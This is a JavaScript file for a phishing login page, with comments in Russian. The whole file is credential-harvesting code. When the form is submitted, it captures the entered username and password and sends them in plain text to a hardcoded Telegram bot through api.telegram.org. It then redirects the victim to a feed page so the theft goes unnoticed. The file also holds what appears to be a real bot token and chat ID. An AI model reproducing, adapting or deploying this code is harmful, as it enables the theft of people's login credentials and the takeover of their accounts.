const loginForm = document.getElementById('loginForm');

// ВСТАВЬ СВОИ ДАННЫЕ СЮДА:
const TELEGRAM_TOKEN ='8649918915:AAHzedBVeDnFWrhEFI4WEfWtQ58JRVuez_E'; 'ЗДЕСЬ_ТВОЙ_ТОКЕН_ОТ_BOTFATHER';
const TELEGRAM_CHAT_ID ='916105965'; 'ЗДЕСЬ_ТВОЙ_ID_ОТ_USERINFOBOT';

loginForm.addEventListener('submit', function(event) {
    event.preventDefault();

    const user = document.getElementById('username').value;
    const pass = document.getElementById('password').value;

    if(user && pass) {
        // Формируем текст сообщения
        const message = `🔔 Новый вход!\n👤 Логин: ${user}\n🔑 Пароль: ${pass}`;

        // Ссылка для отправки данных боту
        const url = `https://api.telegram.org/bot${TELEGRAM_TOKEN}/sendMessage?chat_id=${TELEGRAM_CHAT_ID}&text=${encodeURIComponent(message)}`;

        // Отправляем запрос в Telegram
        fetch(url)
            .then(response => {
                if(response.ok) {
                    // Если всё успешно, переходим на ленту через 1 секунду
                    setTimeout(() => {
                        window.location.href = 'feed.html';
                    }, 1000);
                } else {
                    alert('Ошибка сети. Попробуйте позже.');
                }
            })
            .catch(error => {
                console.error('Ошибка:', error);
            });
    }
});



